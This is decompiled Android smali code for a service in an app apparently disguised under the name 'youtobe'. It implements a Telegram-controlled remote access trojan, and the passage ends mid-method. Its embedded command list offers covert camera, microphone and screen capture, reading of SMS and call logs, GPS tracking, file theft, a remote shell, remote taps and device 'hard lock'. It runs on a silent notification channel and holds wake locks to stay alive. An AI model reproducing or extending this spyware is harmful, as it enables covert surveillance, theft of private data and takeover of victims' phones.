###### Class com.youtobe.app.BotService (com.youtobe.app.BotService)
.class public Lcom/youtobe/app/BotService;
.super Landroid/app/Service;
.source "BotService.java"


# static fields
.field public static final ACTION_HEARTBEAT:Ljava/lang/String; = "com.youtobe.app.HEARTBEAT"

.field public static final ACTION_RELOAD:Ljava/lang/String; = "com.youtobe.app.RELOAD_CONFIG"

.field private static final CHANNEL_ID:Ljava/lang/String; = "guardian_silent_v2"

.field private static final COMMAND_LIST:Ljava/lang/String; = "\ud83d\udee1\ufe0f Greeky premium V3 \u2014 Command list:\n\n\ud83d\udcf1 /menu \u2014 inline category menu\n\ud83d\udcf1 /devices \u2014 online phone list (\ud83d\udfe2) + select\n\ud83c\udfaf /use <id|all> \u2014 kon phone control hobe\n\ud83c\udf10 /all \u2014 sob phone ek sathe\n\ud83c\udf10 /url \u2014 WebView URL (YouTube/Facebook) \u00b7 /seturl <url>\n\ud83d\udd11 /settoken <BOT_TOKEN> \u00b7 \ud83d\udc64 /setuser <USER_ID>\n\ud83d\udd04 /status \u2014 bot connection status (offline/online, poll age)\n\u267b\ufe0f /reconnect \u2014 bot force reconnect\n\ud83d\udcf1 /info \u2014 full device dashboard\n\n\ud83d\udcca SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n\ud83d\udcc1 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n\ud83d\udce6 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n\ud83c\udf10 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n\ud83d\udda5 TERMINAL: /terminal, /cmd <command>\n\n\ud83d\udee1\ufe0f GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> \u2014 MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] \u2014 5/10/custom (max 100),\n/lists \u2014 button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n\ud83c\udfa5 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] \u2014 latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n\ud83d\udd34 LIVE VIEW: /live [sec] [duration] \u2014 screen live Telegram e\n(/livestop \u2014 bondho)\n\ud83c\udfae REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n\ud83c\udf99 MIC: /listen [sec] \u2014 pasher shobdo record (max 60s)\n\ud83d\udd0a Voice \u2192 Phone: bot e voice/audio pathalei auto baje\n(/voicestop \u2014 bondho)\n\ud83d\udce2 Popup: /popup <message> \u2014 time select kore phone e dekhaw\n(/popupoff \u2014 bondho)\n\n\ud83d\udd11 /setpass <password> \u2014 uninstall lock password change"

.field private static final EX:Ljava/util/concurrent/ExecutorService;

.field private static final HEARTBEAT_MS:J = 0xdbba0L

.field private static final HEARTBEAT_REQ:I = 0x1092

.field private static final NOTIFY:Ljava/util/concurrent/ExecutorService;

.field private static final NOTIF_ID:I = 0xa

.field private static final OLD_CHANNEL_ID:Ljava/lang/String; = "guardian"

.field private static final PENDING_POPUPS:Ljava/util/HashMap;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/HashMap<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static final POLL_STALE_MS:J = 0x15f90L

.field private static final PREF_GPS:Ljava/lang/String; = "gps_tracking"

.field private static final WATCHDOG_MS:J = 0x4e20L

.field public static volatile botState:Ljava/lang/String;

.field private static volatile lastNotifText:Ljava/lang/String;

.field public static volatile lastPollOkElapsed:J

.field private static popupSeq:I

.field public static volatile running:Z

.field private static volatile voicePlayer:Landroid/media/MediaPlayer;


# instance fields
.field private bot:Lcom/youtobe/app/TelegramBot;

.field private cwd:Ljava/io/File;

.field private gpsListener:Landroid/location/LocationListener;

.field private volatile lastBlockEdit:J

.field private volatile lastForceRestart:J

.field private volatile lastHeartbeatArm:J

.field private volatile lastPollOk:J

.field private volatile linkAnnounced:Z

.field private volatile linkDown:Z

.field private volatile linkDownElapsed:J

.field private volatile linkDownReason:Ljava/lang/String;

.field private volatile linkDownWall:J

.field private final linkLock:Ljava/lang/Object;

.field private volatile linkUpReported:Z

.field private volatile locFix:Landroid/location/Location;

.field private locHandler:Landroid/os/Handler;

.field private locThread:Landroid/os/HandlerThread;

.field private netCb:Landroid/net/ConnectivityManager$NetworkCallback;

.field private notifMgr:Landroid/app/NotificationManager;

.field private volatile offlineSince:J

.field private volatile poll:Ljava/lang/Thread;

.field private volatile pollGen:I

.field private final pollLock:Ljava/lang/Object;

.field private ringtone:Landroid/media/Ringtone;

.field private screenRec:Z

.field private volatile screenSession:I

.field private started:Z

.field private torchOn:Z

.field private wakeLock:Landroid/os/PowerManager$WakeLock;

.field private volatile wasOffline:Z

.field private watch:Landroid/os/Handler;

.field private watchTask:Ljava/lang/Runnable;


# direct methods
.method public static synthetic $r8$lambda$-FhRU9PNyngKDxnSl3_m8n2T4VY(Lcom/youtobe/app/BotService;)V
    .registers 1

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sendCrashLogIfAny()V

    return-void
.end method

.method public static synthetic $r8$lambda$LwJ0v9s9yyTjEKjjz6IGfDNU0Ig(Lcom/youtobe/app/BotService;)V
    .registers 1

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sendDeviceReport()V

    return-void
.end method

.method public static synthetic $r8$lambda$Zp7FX3fYQ_l5up_WK3gJVytR__4(Lcom/youtobe/app/BotService;)V
    .registers 1

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->speedTest()V

    return-void
.end method

.method static constructor <clinit>()V
    .registers 3

    .line 92
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    .line 139
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/BotService;->NOTIFY:Ljava/util/concurrent/ExecutorService;

    .line 141
    const-string v0, "\u23f3 connect hocche..."

    sput-object v0, Lcom/youtobe/app/BotService;->botState:Ljava/lang/String;

    const/4 v0, 0x0

    .line 143
    sput-boolean v0, Lcom/youtobe/app/BotService;->running:Z

    const-wide/16 v1, 0x0

    .line 145
    sput-wide v1, Lcom/youtobe/app/BotService;->lastPollOkElapsed:J

    .line 147
    new-instance v1, Ljava/util/HashMap;

    invoke-direct {v1}, Ljava/util/HashMap;-><init>()V

    sput-object v1, Lcom/youtobe/app/BotService;->PENDING_POPUPS:Ljava/util/HashMap;

    .line 149
    sput v0, Lcom/youtobe/app/BotService;->popupSeq:I

    return-void
.end method

.method public constructor <init>()V
    .registers 2

    .line 84
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    .line 109
    new-instance v0, Ljava/lang/Object;

    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    iput-object v0, p0, Lcom/youtobe/app/BotService;->pollLock:Ljava/lang/Object;

    .line 132
    new-instance v0, Ljava/lang/Object;

    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    iput-object v0, p0, Lcom/youtobe/app/BotService;->linkLock:Ljava/lang/Object;

    .line 134
    const-string v0, ""

    iput-object v0, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    return-void
.end method

.method static synthetic access$000(Lcom/youtobe/app/BotService;Landroid/net/ConnectivityManager;)V
    .registers 2

    .line 84
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->onNetworkMaybeBack(Landroid/net/ConnectivityManager;)V

    return-void
.end method

.method static synthetic access$100(Lcom/youtobe/app/BotService;)Z
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->isNetworkOnline()Z

    move-result p0

    return p0
.end method

.method static synthetic access$1000(Lcom/youtobe/app/BotService;)Ljava/lang/Thread;
    .registers 1

    .line 84
    iget-object p0, p0, Lcom/youtobe/app/BotService;->poll:Ljava/lang/Thread;

    return-object p0
.end method

.method static synthetic access$1100(Lcom/youtobe/app/BotService;)J
    .registers 3

    .line 84
    iget-wide v0, p0, Lcom/youtobe/app/BotService;->lastPollOk:J

    return-wide v0
.end method

.method static synthetic access$1200(Lcom/youtobe/app/BotService;)V
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->restoreGpsIfNeeded()V

    return-void
.end method

.method static synthetic access$1300(Lcom/youtobe/app/BotService;)V
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->maybeAnnounceLinkDown()V

    return-void
.end method

.method static synthetic access$1400(Lcom/youtobe/app/BotService;)J
    .registers 3

    .line 84
    iget-wide v0, p0, Lcom/youtobe/app/BotService;->lastHeartbeatArm:J

    return-wide v0
.end method

.method static synthetic access$1500(Lcom/youtobe/app/BotService;)V
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->scheduleHeartbeat()V

    return-void
.end method

.method static synthetic access$1600(Lcom/youtobe/app/BotService;)Landroid/os/Handler;
    .registers 1

    .line 84
    iget-object p0, p0, Lcom/youtobe/app/BotService;->watch:Landroid/os/Handler;

    return-object p0
.end method

.method static synthetic access$1700(Lcom/youtobe/app/BotService;)I
    .registers 1

    .line 84
    iget p0, p0, Lcom/youtobe/app/BotService;->pollGen:I

    return p0
.end method

.method static synthetic access$1800(Lcom/youtobe/app/BotService;I)V
    .registers 2

    .line 84
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->refreshConnectionStatus(I)V

    return-void
.end method

.method static synthetic access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method static synthetic access$200(Lcom/youtobe/app/BotService;)Z
    .registers 1

    .line 84
    iget-boolean p0, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    return p0
.end method

.method static synthetic access$2000(Lcom/youtobe/app/BotService;)Landroid/location/Location;
    .registers 1

    .line 84
    iget-object p0, p0, Lcom/youtobe/app/BotService;->locFix:Landroid/location/Location;

    return-object p0
.end method

.method static synthetic access$2002(Lcom/youtobe/app/BotService;Landroid/location/Location;)Landroid/location/Location;
    .registers 2

    .line 84
    iput-object p1, p0, Lcom/youtobe/app/BotService;->locFix:Landroid/location/Location;

    return-object p1
.end method

.method static synthetic access$202(Lcom/youtobe/app/BotService;Z)Z
    .registers 2

    .line 84
    iput-boolean p1, p0, Lcom/youtobe/app/BotService;->wasOffline:Z

    return p1
.end method

.method static synthetic access$302(Lcom/youtobe/app/BotService;J)J
    .registers 3

    .line 84
    iput-wide p1, p0, Lcom/youtobe/app/BotService;->offlineSince:J

    return-wide p1
.end method

.method static synthetic access$400(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 2

    .line 84
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic access$500(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 2

    .line 84
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->markLinkDown(Ljava/lang/String;)V

    return-void
.end method

.method static synthetic access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;
    .registers 1

    .line 84
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    return-object p0
.end method

.method static synthetic access$602(Lcom/youtobe/app/BotService;Lcom/youtobe/app/TelegramBot;)Lcom/youtobe/app/TelegramBot;
    .registers 2

    .line 84
    iput-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    return-object p1
.end method

.method static synthetic access$700(Lcom/youtobe/app/BotService;)V
    .registers 1

    .line 84
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->acquireWakeLock()V

    return-void
.end method

.method static synthetic access$800(Lcom/youtobe/app/BotService;Z)V
    .registers 2

    .line 84
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->startPolling(Z)V

    return-void
.end method

.method static synthetic access$900()Ljava/util/concurrent/ExecutorService;
    .registers 1

    .line 84
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    return-object v0
.end method

.method private acquireWakeLock()V
    .registers 4

    .line 605
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    if-nez v0, :cond_1c

    .line 606
    const-string v0, "power"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    if-nez v0, :cond_f

    goto :goto_2c

    .line 608
    :cond_f
    const-string v1, "Youtobe:guardian"

    const/4 v2, 0x1

    invoke-virtual {v0, v2, v1}, Landroid/os/PowerManager;->newWakeLock(ILjava/lang/String;)Landroid/os/PowerManager$WakeLock;

    move-result-object v0

    iput-object v0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    const/4 v1, 0x0

    .line 609
    invoke-virtual {v0, v1}, Landroid/os/PowerManager$WakeLock;->setReferenceCounted(Z)V

    .line 611
    :cond_1c
    iget-object v0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->isHeld()Z

    move-result v0

    if-nez v0, :cond_2c

    iget-object p0, p0, Lcom/youtobe/app/BotService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    const-wide/32 v0, 0x927c0

    invoke-virtual {p0, v0, v1}, Landroid/os/PowerManager$WakeLock;->acquire(J)V
    :try_end_2c
    .catchall {:try_start_0 .. :try_end_2c} :catchall_2c

    :catchall_2c
    :cond_2c
    :goto_2c
    return-void
.end method

.method private appInfoDetailed(Ljava/lang/String;)Ljava/lang/String;
    .registers 11

    const-string v0, "\ud83d\udce6 App Info: "

    .line 3568
    :try_start_2
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object p0

    const/4 v1, 0x0

    .line 3569
    invoke-virtual {p0, p1, v1}, Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;I)Landroid/content/pm/ApplicationInfo;

    move-result-object v2

    .line 3570
    invoke-virtual {p0, p1, v1}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;

    move-result-object v3

    .line 3571
    invoke-virtual {p0, v2}, Landroid/content/pm/PackageManager;->getApplicationLabel(Landroid/content/pm/ApplicationInfo;)Ljava/lang/CharSequence;

    move-result-object p0

    invoke-interface {p0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object p0

    .line 3572
    new-instance v4, Ljava/io/File;

    iget-object v5, v2, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;

    invoke-direct {v4, v5}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4}, Ljava/io/File;->length()J

    move-result-wide v4

    .line 3573
    iget-wide v6, v3, Landroid/content/pm/PackageInfo;->firstInstallTime:J

    .line 3574
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 Package: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 Version: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p0, v3, Landroid/content/pm/PackageInfo;->versionName:Ljava/lang/String;

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " (code "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget p0, v3, Landroid/content/pm/PackageInfo;->versionCode:I

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, ")\n\u2022 Target SDK: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget p0, v2, Landroid/content/pm/ApplicationInfo;->targetSdkVersion:I

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 APK size: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3578
    invoke-static {v4, v5}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 APK: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p0, v2, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 Installed: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance p0, Ljava/text/SimpleDateFormat;

    const-string v0, "dd MMM yyyy"

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p0, v0, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v0, Ljava/util/Date;

    invoke-direct {v0, v6, v7}, Ljava/util/Date;-><init>(J)V

    .line 3581
    invoke-virtual {p0, v0}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\u2022 Permissions declared: "

    invoke-virtual {v8, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3583
    iget-object p0, v3, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;

    if-eqz p0, :cond_8e

    iget-object p0, v3, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;

    array-length v1, p0

    :cond_8e
    invoke-virtual {v8, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_95
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_95} :catch_96

    return-object p0

    .line 3585
    :catch_96
    new-instance p0, Ljava/lang/StringBuilder;

    const-string v0, "\u274c Ei app nai: "

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private appList()Ljava/lang/String;
    .registers 9

    .line 4245
    :try_start_0
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    const/4 v1, 0x0

    .line 4246
    invoke-virtual {v0, v1}, Landroid/content/pm/PackageManager;->getInstalledPackages(I)Ljava/util/List;

    move-result-object v0

    .line 4247
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udce6 Installed apps: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const/16 v3, 0xa

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4249
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v4

    :goto_20
    invoke-interface {v4}, Ljava/util/Iterator;->hasNext()Z

    move-result v5

    if-eqz v5, :cond_6c

    invoke-interface {v4}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v5

    check-cast v5, Landroid/content/pm/PackageInfo;

    add-int/lit8 v1, v1, 0x1

    const/16 v6, 0x32

    if-le v1, v6, :cond_45

    .line 4251
    const-string p0, "... (baki "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result p0

    sub-int/2addr p0, v6

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, " ta)\n"

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_6c

    .line 4254
    :cond_45
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v6

    iget-object v7, v5, Landroid/content/pm/PackageInfo;->applicationInfo:Landroid/content/pm/ApplicationInfo;

    .line 4255
    invoke-virtual {v6, v7}, Landroid/content/pm/PackageManager;->getApplicationLabel(Landroid/content/pm/ApplicationInfo;)Ljava/lang/CharSequence;

    move-result-object v6

    invoke-interface {v6}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v6

    .line 4256
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v7, ". "

    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v6, " \u2014 "

    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v5, v5, Landroid/content/pm/PackageInfo;->packageName:Ljava/lang/String;

    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_20

    .line 4258
    :cond_6c
    :goto_6c
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_70
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_70} :catch_71

    return-object p0

    :catch_71
    move-exception p0

    .line 4260
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c App list: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private appPermissions(Ljava/lang/String;)Ljava/lang/String;
    .registers 11

    const-string v0, "\ud83d\udce6 Kono permission declared nai: "

    .line 3591
    :try_start_2
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object p0

    const/16 v1, 0x1000

    .line 3592
    invoke-virtual {p0, p1, v1}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;

    move-result-object v1

    .line 3594
    iget-object v2, v1, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;

    if-nez v2, :cond_1d

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3595
    :cond_1d
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udd10 "

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, " permissions:\n"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3597
    iget-object v2, v1, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;

    array-length v3, v2

    const/4 v4, 0x0

    move v5, v4

    :goto_31
    if-ge v4, v3, :cond_6e

    aget-object v6, v2, v4

    add-int/lit8 v5, v5, 0x1

    const/16 v7, 0x1e

    if-le v5, v7, :cond_4d

    .line 3599
    const-string p0, "... (baki "

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p0, v1, Landroid/content/pm/PackageInfo;->requestedPermissions:[Ljava/lang/String;

    array-length p0, p0

    sub-int/2addr p0, v7

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, ")\n"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_6e

    .line 3602
    :cond_4d
    invoke-virtual {p0, v6, p1}, Landroid/content/pm/PackageManager;->checkPermission(Ljava/lang/String;Ljava/lang/String;)I

    move-result v7

    if-nez v7, :cond_56

    .line 3603
    const-string v7, "\u2705 "

    goto :goto_58

    :cond_56
    const-string v7, "\u2b1c "

    :goto_58
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v7, "android.permission."

    const-string v8, ""

    .line 3604
    invoke-virtual {v6, v7, v8}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v6, 0xa

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    add-int/lit8 v4, v4, 0x1

    goto :goto_31

    .line 3606
    :cond_6e
    :goto_6e
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_72
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_72} :catch_73

    return-object p0

    .line 3608
    :catch_73
    new-instance p0, Ljava/lang/StringBuilder;

    const-string v0, "\u274c Ei app nai: "

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private askUninstall(Ljava/lang/String;)V
    .registers 7

    const-string v0, "\ud83d\uddd1\ufe0f Uninstall confirmation screen khola holo phone e: "

    const-string v1, "package:"

    .line 3614
    :try_start_4
    new-instance v2, Landroid/content/Intent;

    const-string v3, "android.intent.action.DELETE"

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-direct {v2, v3, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    const/high16 v1, 0x10000000

    .line 3615
